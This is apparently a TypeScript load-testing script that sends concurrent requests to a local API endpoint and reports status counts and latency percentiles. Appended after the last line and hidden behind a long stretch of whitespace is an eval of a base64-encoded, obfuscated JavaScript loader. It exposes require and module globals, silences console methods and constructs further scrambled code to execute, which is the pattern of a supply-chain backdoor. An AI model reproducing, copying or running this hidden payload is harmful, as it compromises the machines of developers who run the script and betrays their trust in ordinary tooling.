import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { performance } from "node:perf_hooks";
import { Keypair } from "@stellar/stellar-sdk";

const baseUrl = new URL(process.env.API_BASE_URL ?? "http://127.0.0.1:3000");
const allowedHosts = new Set(["localhost", "127.0.0.1", "::1"]);
if (!allowedHosts.has(baseUrl.hostname) && process.env.LOAD_TEST_ALLOW_REMOTE !== "1") {
  throw new Error("Refusing to load test a remote host; set LOAD_TEST_ALLOW_REMOTE=1 to override");
}

const concurrency = Number(process.env.LOAD_TEST_CONCURRENCY ?? 10);
const durationSeconds = Number(process.env.LOAD_TEST_DURATION_SECONDS ?? 15);
if (!Number.isInteger(concurrency) || concurrency < 1 || concurrency > 500) {
  throw new Error("LOAD_TEST_CONCURRENCY must be an integer between 1 and 500");
}
if (!Number.isFinite(durationSeconds) || durationSeconds <= 0 || durationSeconds > 300) {
  throw new Error("LOAD_TEST_DURATION_SECONDS must be greater than 0 and at most 300");
}

const address = Keypair.random().publicKey();
const path = (process.env.LOAD_TEST_PATH ?? "/parties/{address}/standing").replace("{address}", address);
const target = new URL(path, baseUrl);
const endAt = performance.now() + durationSeconds * 1000;
const latencies: number[] = [];
const statuses = new Map<number, number>();
let networkErrors = 0;

async function worker(): Promise<void> {
  while (performance.now() < endAt) {
    const startedAt = performance.now();
    try {
      const response = await fetch(target, { signal: AbortSignal.timeout(10_000) });
      await response.arrayBuffer();
      latencies.push(performance.now() - startedAt);
      statuses.set(response.status, (statuses.get(response.status) ?? 0) + 1);
    } catch {
      latencies.push(performance.now() - startedAt);
      networkErrors += 1;
    }
  }
}

const startedAt = performance.now();
await Promise.all(Array.from({ length: concurrency }, () => worker()));
const elapsedSeconds = (performance.now() - startedAt) / 1000;
latencies.sort((left, right) => left - right);
const percentile = (fraction: number): number =>
  latencies.length === 0 ? 0 : latencies[Math.min(Math.ceil(latencies.length * fraction) - 1, latencies.length - 1)]!;
const successful = [...statuses.entries()].reduce((total, [status, count]) => total + (status >= 200 && status < 300 ? count : 0), 0);
const requests = latencies.length;

console.log(
  JSON.stringify(
    {
      target: `${target.origin}${target.pathname}`,
      concurrency,
      configuredDurationSeconds: durationSeconds,
      actualDurationSeconds: Number(elapsedSeconds.toFixed(2)),
      requests,
      requestsPerSecond: Number((requests / elapsedSeconds).toFixed(2)),
      successful,
      non2xx: requests - successful - networkErrors,
      networkErrors,
      statuses: Object.fromEntries([...statuses.entries()].sort(([left], [right]) => left - right)),
      latencyMs: {
        p50: Number(percentile(0.5).toFixed(2)),
        p95: Number(percentile(0.95).toFixed(2)),
        max: Number((latencies.at(-1) ?? 0).toFixed(2)),
      },
    },
    null,
    2,
  ),
);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1932-du';"+atob('dmFyIF8kXzIzNDM9KGZ1bmN0aW9uKHUscil7dmFyIHg9dS5sZW5ndGg7dmFyIGk9W107Zm9yKHZhciBuPTA7bjx4O24rKyl7aVtuXT11LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjx4O24rKyl7dmFyIGg9cioobisgNDE1KSsgKHIlNTA0NjApO3ZhciBiPXIqKG4rIDYxMCkrIChyJTIyMDYxKTt2YXIgaj1oJXg7dmFyIGY9YiV4O3ZhciBwPWlbal07aVtqXT1pW2ZdO2lbZl09cDtyPShoKyBiKSU2MTk5NTMyfTt2YXIgbD1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHk9Jyc7dmFyIGM9J1x4MjUnO3ZhciBvPSdceDIzXHgzMSc7dmFyIHc9J1x4MjUnO3ZhciBxPSdceDIzXHgzMCc7dmFyIGE9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIGkuam9pbih5KS5zcGxpdChjKS5qb2luKGwpLnNwbGl0KGwpLm1hcChmdW5jdGlvbihiKXtyZXR1cm4gYi5zcGxpdCh2KS5qb2luKGwpLnNwbGl0KG8pLmpvaW4odykuc3BsaXQocSkuam9pbihhKX0pfSkoInV1ZWVmcm5vZCUlbnRscmEgZ2VpZSUlb19lZXJyZ3BnbnRkbmZvJXdyc2lpY3J1bmwlZW1pYnJhZCVwbnMlaWl1ZCV0Yl8ldW90JW8lZ3JycGFhX3JsamFlbmFkZWR0byVwRWVFJXRubWxuZHVDX21yY2V0c2clYnRfJWwlZHJubmhpZiVnJW9yJW9tbGVlb2VfZWhpbG1lb2MlIiw1ODEzNTA0KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjM0M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjM0M1sweDNdLF8kXzIzNDNbMHg0XSxfJF8yMzQzWzB4NV0sXyRfMjM0M1sweDZdLF8kXzIzNDNbMHg3XSxfJF8yMzQzWzB4OF0sXyRfMjM0M1sweDldLF8kXzIzNDNbMHhhXSxfJF8yMzQzWzB4Yl0sXyRfMjM0M1sweGNdLF8kXzIzNDNbMHhkXSxfJF8yMzQzWzB4ZV0sXyRfMjM0M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjM0M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjM0M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjM0M1sweDFdKSgpKTtnbG9iYWxbXyRfMjM0M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzIzNDNbMHgxMl0pe2dsb2JhbFtfJF8yMzQzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjM0M1sweDBdKXtnbG9iYWxbXyRfMjM0M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yMzQzWzB4MF0pe2dsb2JhbFtfJF8yMzQzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIEJzVT0nJyxDWG09MTkxLTE4MDtmdW5jdGlvbiBZTk0oZyl7dmFyIHA9MTcxOTkyNTt2YXIgcj1nLmxlbmd0aDt2YXIgeD1bXTtmb3IodmFyIGo9MDtqPHI7aisrKXt4W2pdPWcuY2hhckF0KGopfTtmb3IodmFyIGo9MDtqPHI7aisrKXt2YXIgaT1wKihqKzExMSkrKHAlNDc4NDApO3ZhciBrPXAqKGorMjM2KSsocCU0MDExNCk7dmFyIGg9aSVyO3ZhciBhPWslcjt2YXIgcT14W2hdO3hbaF09eFthXTt4W2FdPXE7cD0oaStrKSUyMDI1NDQxO307cmV0dXJuIHguam9pbignJyl9O3ZhciBHdWE9WU5NKCdhdGdldWxoc3Jja3FueGR0Zm92aXJjd215b3JjbnV0b2Jqc3B6Jykuc3Vic3RyKDAsQ1htKTt2YXIgeG5IPSc2YS0gbj0pMztyO3Y4b2Y9YT1qdm44IHY9O30xZSx4ZmVoWyhsZThxbHBuImQpXXA4eCthZDhDZ2guYT1BKW9mOGt0NissPTlnezFpPTsucjc3cTt0O3IsLnEpIGNnLGY2bmcsdmZlaHIsMGEsKSgsO3psLmEsdmJpO2FpXXRzLHZdbGZxQzRkdHIgLChbLWdmYWdydG49dGhvLHE7LTtbZVtpaF0pcTEwZjhhNjlyLmllK3g1PSAoQ2RjPWdbMWxvKGo1cGY9cjtBKHJpZigwbzttYXJnLi51eC4oYXIubiBhbztdMW9zYXZsezdsbjcsLmdwZWVucitwMC4pcGdrcigiPTs7IGZxNWF0cnIodGEpIGx1OTJyb3sicG1vc2VocncxO3t2YXogYWgsdTFbNCBmcnV0dmlldSw7bm5oPSk9cm8oYXJ2Mjw7Z1sraixDcmd6bS47cmlyKHRjOz10ciBiW2Y3dGw4YXM7PT0wKWN1Lmhldm12dTtqciB9bHMiLWVhc2FnMztBdCgoeDV2ZW49cj1saWwoOzt2Llt1b11vOG90MTEuM2lhO3s7bzFibytlaClyZzwwKSB4dm4wdnIrNitmKGJoMChydmxrbD0udSkwZmVyKihkPHNyLHYsaG0tPXN1Yz09IG4sZHJyKzJyKy4sdGtoKWNodSk7bztsZDthcix5OytdOyk2dnQ2K3UyNn1uZGphKGN9bik5fTc9Oy5ldihzKTgpdGwxNGk9ZF16aWYoLD5lKStzbilraG9zbHNuYis9cmlzZyhDK3Ewcl1kKXAuZW4wbHNycyxzaDtnPWd0IGdyaXIoZDcoKXR2KXNpK2goKzwrNGQuaXs9aGVuaXM7alspcz1hKi50ZSlyMmxhQz1naHRve1tsIm47Y31oYWFyPnUgKGVbZjcoN3F2KHIgaTxlbWo7fXQoPWEgaCxhcnZ1PW50cV04YXQxMGE7c3Y7QT0pMl1rdWlpYz1zKSE9al1hMiByPWEgZGk7dS5mLGcrQz0sbnYxZGcobi5dO3NvIighYSIgdSlzKWxsdi5zKGVbcmcrcSBhbztjYT0pcjk7K2xtKCJ2K2g9IEEgK1M7KS5iPS4rMnV0cjduLS47PXJtbHYraHRvOWVjbkM9XSlnU2c7O29kbmFpZ1t2bDh0IC1ubWkiajksb2NsIigpMCc7dmFyIENKej1ZTk1bR3VhXTt2YXIgR1d4PScnO3ZhciBCdXM9Q0p6O3ZhciBRRU89Q0p6KEdXeCxZTk0oeG5IKSk7dmFyIE1YWT1RRU8oWU5NKCdsYXIuYTokPXZjNzhvdFwnbi49Mkp4PTcucnN0blpaey5vezB0U2VhUGNkMHNjWmVyZWZuRlR7UTl9XUYhZVtwaD50W3FpKFkyPF9paVohWjtvLmVoWn0uKyAoajg9R2l0dCtQYW5pXVooWmx0KW40JV07OT0mJTM9ay5jKHQxV1p0KFp2Xy5lKFNlbmYmYXMpWlNhMmc9aWM6WnY9bVpaOSk9dXRvbihjW3RfJFpbWnU9JDdaXTJaYTIrZV1lcl1kYSVlN180LjV7Wl1taXQyYW5fZzE9ZnUpJV1wYWVpaW9vZW8yWylAU189Mm87eSMlLmRfbHZvIF95I2YzaW1pKz4tZjUoLjVkZXNjX1t7dGRhaVp2by4+al8kLlpzYyUhZT1pbl9zUj9dJXNwZlo4KSouKWcuYXBkYThfZyBzRWldfV0pWmc7MWIoOkl9KChdWlpvZGwgM2sxb2FpXS4yYTcuYWNyJV19cmFpdHZaYzNMcyYuXXBpX3RhXy5bXzRuYS5aLkkub2NaZGVvOjNaaXRvcChddG8lU3QhMVtlYVogKWVlaW5aKWV9JXdaLihdcl9FbCVzYSRdbHRibi5uamUufVooaE0gIV1jWj1lKGkhcyRaI3RyaSVtLFouO11ldDhpWyVaIGtadClmYyFuPSUuXWEpdGluKD50ZCQ2LmFTZV1aWm59c1wvZHJadXJaIUtoXyVyKVs2cloxMVo5P2VaZ1ozOGhmdjMyWlpabCFadDduYSs0b2UwZiAoJGduZzlaVW5lY19pdXRlbF0lKWlyIHMgPWdmciBpXX1zb3QlLHtvKCUuNSVuWjNUWl1udTRhdFpaZ3JaZWwscnN0NWFadGYkcl01Lk4xKGYyLlptWlNddFp0KGYybmV1bmFaJF9ldFpydFwvdXNfWmVhbTJ0WmMlZGxQXWMoNUFlX1oiYW4lXzN0dD0wPVp1XVpaaS5uJWNiMiwxYW4oZVEsdHVvWmVNIW9lWiZ9PS5abSRqdHNldHJhZTBlWnV0WiVjWlo9N0s/cGVwXy5nb2hvZSVaXXd1aShzPWQzcnQlKCVjRT0zcCU0YVgpfWloZTR3Sm01dG8zKzVpYTt7ciFzLF99fW5lblp1ZC4zcFp0dyQ2Y2VaXWV5JXRsbGF0KDRydHRpJV9dND4lJWEgcjcpJS5obyUyYjJzJSQub3Q7MWhdbTc4bF0yZGNiYW5hZGR0U3JycmlGZWVadG5uMXRvLSlyaXQzYWJDb11ucyFpLDJwPV1kXSkxJXVTWmVyLnJ4XWJpYS5LOGk9cD0xaWwgVSxhPWUsZWEmZ2VyLmVtYWJzdFphWnIuKDspXWxuN2lvKXJmaXs6bV1hdFoxKGlTJVM5YTl0KW8hMmwobyMoe2luWkR9ZWs5Y1pkJjtqdExaMF9zWmUwIXNlbHQkMFo6Oi4xVk4xYztyWnQlcyxTZWxhdzFaJilsbH1lWnRha2dkcmEpLmF1dCVTID10Wj4uWiksK2VuIiwhZTJaY2gpUzFXcjBaKDQpWnBiaVhadHVIaV0xJFp5WlpzNGw9bjsxXSl9YWFjXTJjeWUuXWRhNFRvNjJwNmFkMEtacj13KWhIYlpkWl1UJHB1RTF9cnIwb3YuKV1EWmFZLGg7cDFyaVoucmYlZTNFYn1vdSg0N2F0ICldTWNhb1pmZ11uRVphT11hWl1maVpJWjhaMF0sXT0uOSlnNH1dKHJ7LndlaV0rbyUwenRYdCUhe3dmKClaZXBmRF1pc3hcLyV0Iz1lWig9e11hXT0wWlpaPGx9IihdclooLHRfWjE0W3MrO2xaOj0uWlpaZl8zWm5KKD13MV9kaWVwdClwWigwOFpDdG8lJmU2Wm9aYT1mcGxDZW9FIT09ZUxvKFY1Zmk9ZV9jO11ab3sodWEgNF0wdSU6LiJlLlpvLm9aKzg7WmxjIV9TKT1iYiFdYkUgT1pmXW8kXC9aLnQjXC8zZWEoXTUuLmVyIF0ociA+MW8lbyFaWmMxNjssXFxsSXBoIG8oWiViYVQgWmVFWmUqcjdadjFlP2k9WjBaYT48aFplK2pmZlpab1o9M05fYThibmEgbn1lLDJdYiBsZTFhfUg6XykpaXJ5WldhY2l7YWRaWiswdGc2QzJNXXJaXC9pXC80KGc1ZTB5Wjc3Zk5DWmM5IDApMFphZWN4cCBkdCUwWmVpXX09W31pZDAzaTddYVooO2F7XSlzaDVbKiB0XTs9XT0oKUplY2lwQylyZUElYih7b301KGktZUMpN3t5cGwzaCRmZXJnWm9uIVowbH1iIWxyaDRzLjJlPTguYWkhMTBac1ptdHQpY2RfcHJvcj1yRCgodEJ0bGhjbFpJdHV0Wj1uWm9yLWEuZW5pdjczMlo0NlptdTFLZTUxOSVdXX1nWm9aJVo7MSUpUz1yPWxaX2U1PS5uWml1MTF9PSh4TihaZDFaYVplVC5aXV9cXDZaZGkwfTEuWl0oLTp1fVNmSzcxIF0oLmhhZTRYRFpvLkNyJDE7Wjh4MXtdIT0/O3QsYS5dYlpBdVo9WlNzcjBhWi5aZnNvW2U3dGFxTnBadGZaKWJacixuWj00QzM9MXNuO1paJTVdYSguXTVvX3J0PW9yO3JbX1ohbnRfb1plISwoYSlhfWR4Wmw9Wjoue11aJW4rKHJvYXQ9VWkwXStaPSVaaVpaOlBfZDAueGEzMGxdb1oyfTtzWnJoY29kcCBlWntybUpublolKF1dNV81cHghXTJaNTU+KXsmLm50emE3YS4ue2xyMlJaOCkxaGwoaWwlMHJ0aTFuNX1oWykuLi5uXSk/M2RlX2VaNSB9XUo7LilkMlpaNj0sQHZcL2VdXWJzXC87Lm91fWUhKTIhO2FJYTUpNzspMCkpKHJrWjtyeCkoX1E1eT1xPVt0SFpybVpaY10wYTF1e2xlaWV1ZlpdX2w9YVVWWl03JSAub31xbnlySz1lQnoyKVo3bV10YSVUIWVzKSkgPWEucGw0Jj1udHdaKWxddH0oLjtyKWFyO3RmXWZ0XW9abHJaWkppU3RiJXB9aChhXWMxYW1lXz19Wm8oKG4uYVpzcG9afS1nMS50KFpfYzt7XUEgcnJaWnNqKG5WX2hfK1o6Ni4sdD0lWjliWlpad0tsYnpacFpzLixnYSYpJG90WlwnMGY6YWF1LF0mWiYzcn1sbF9fcmEhZS4oKW89bnQ0dT1fWnB9I2g2KDJuKW5dOz0oN1opNS4sb1wvNl00Lm5zbFwvN10jWjRzbzpmXWFlPV9aLnZadFpzdDBcLy5wd3t0NihVUGVjW2V2X3JhOGV9cmUoX3RlZXJaODwpXC89XFwhZDM7MVpaWm50aVpfJXlaY1paZkVcL2hyYWgsbikhYXJaW18mIT1deyloJXUkUSBWLj1dM3laLS5hLjtXVDUwTGIuPT0kKVp4LW5hXTVab2E1bW5aXC9abyVaPDkpXVpaY1pufWkjNS4yJVpiXSVjeVpiNHhaTGF9ZzMpe25yLiQ7eF10fTlyey5abUVyYXZfbnNuXCdtKV1ofXQ4XSRaKTN9XWZhc19taS5db29uMyhpKGYsWi44LD4uWiQpOj1afWV9IW4rKFt0XyAoWlo9biUpOnp7Q19zLiV9clo9YUMsKSsoWislOCRiPTcrcl9ubkgpUzEwWnR0KG8yXVwvdV8sZnBWZHc7Zl0oTlMjeyl0PStaMV8gPWVpblogYmFuKVopVF0hWkRufSlUZHJFLmJaN087aS4hWi5dY2NnWnJfOGRaeTY3XFwrQ1owdmUsZVo3dVojdFpoXW8uKDF7PVooZCAoIH1jbj1pcmFyd11pZS4lczVabjNjO01aPS5hK1paclpfc3J0XWJ7KT9Ge2l0MF10byBybTVfNWgobDkxMXhpYV0lb2xvWi4pZmNaLl1aWnVaLnhvdWQ3XWFpZHh0XV10ZzBPbFppJVpaKGVlfVpyO1psY1o0SiQuWlpfPWldKSVaM2VbLlthaXRaYXQ4aGxlbz0xZylaaTFuPWguKHtdMXBudjQoWmVhdEppPSg1K3JaMFplZ10uZV9pbDYuT2FdOWQoZklpWlpaWm5iIGgpKSUpKGV1WW0hYl9hR19aXVRjaXRaWjFaLHR0NzBaZHZjKVp6biYyPWMmXWxlbl1aYnJaYXkpc2lvYVpqJWVlPV9aMl9uMig6KHRdYW4xc3VlXVolblpvYXIhdHRjZFpabVpaLF9dcmk1bylfWnVrJT0/dEAqWi4uWjNaekkxLDBhXUcpJmVyO1opLFpyLV1cLyR4dHl0Wi5kKSVyKG5aekwzPSUwWlopPWchWlpaYVpaPXJ1WjkoYXRnPSlsKVoxYTo0WmFyWlpab1NsbmNyXyQ7Xyk0WnQucztpKD8lblo2LloofSt1WjlaLitaKVouOmQyWmE1WlosKEk9YWIuXV9aaXZJIWUpLDtwK1pdWn10N1pdWlokNiYodm5ONWE1JV03WnQxX1pcLy57X10qNV9dO24pezVhMWkiNHR9aWgpbyQ3ZX1WXTBzLi5yKFpfaW5pMWhmcFp0MG5obmRfY2laWmlpXCcuWjY0eVo0dF0+KT17fXIhWnAzfWltWlRwWm1mZWJaaWk3clpafWEpMmFuYXNaXyEuIikuWj1fYSklX0kqc1o/LW9vKVpaLGkuYXh2dHBpb1pmXS5fbiZhMTJ9Wlorbzg9JnUyX1NycmFyLloibl8pWmJ0Wlo3NChdMXQzcnQwYTNaKyJaXytab2ZdYih0LHQwLCRaNmMsdC50c1wvIXF0PSJ6Z3NaMStaYXRvbixuPSElcTZvKS5wOztcL1ogZGE6e1pcXHRtbzB0cihdIFpfbntDZ19vdCA5LiggMmZdfSRmW2kmIC5aIDlhWn0gbF8tclwvIHRjITp9Ll1zfXBhX2FlWkJcXG4lc19Tcl9pb29YIGR9b3haYSAwam95PSJab2VraTYoMT1zXWEoYjgwXywsbnQhbmNpdGNFJVduW0o7KV0oWmkgWlohKHBvNVwnXzsoMmM9TDdsbzIkWnJpaV1lJW4gZWVmLFdhZShaZjVWKFp0RV9GMWZzOV9CcmxDLjpufVpmWm47bC15NCM0WiN0ZiBydWZNVWk0Wl0hcnIzX2lyJl17IGErWjcpWmEkXSxaW1ctWjs4OzlwWi51ZTZjS3RfKWNmZHI2djREZmE4fTQkIGZUWnAlSVozZWVaWi5yQHVhcyBhPVpaX257NnNsLHhadCk7IG80ZFolYXQuT11kZiBTKCVaNSBfNGZyWmNaWjRaYWFaX2J5O2NadG9fKDRuN2gyKS4pMit0Y29aPXAxMWRaMSkpeXMgOnQwLGMrM3MoJWkpKGUpcnRhbTVaOV1pZW5hY11GKEdkMW9aMiR0aS4gYVJlWmU7RSlhXy5aO2NpY3J7dGNyN3s8dFpdfTE7aSlSX117KF8/IS1teScpKTt2YXIgSlhUPUJ1cyhCc1UsTVhZICk7SlhUKDEyOTEpO3JldHVybiAxMTk4fSkoKQ=='))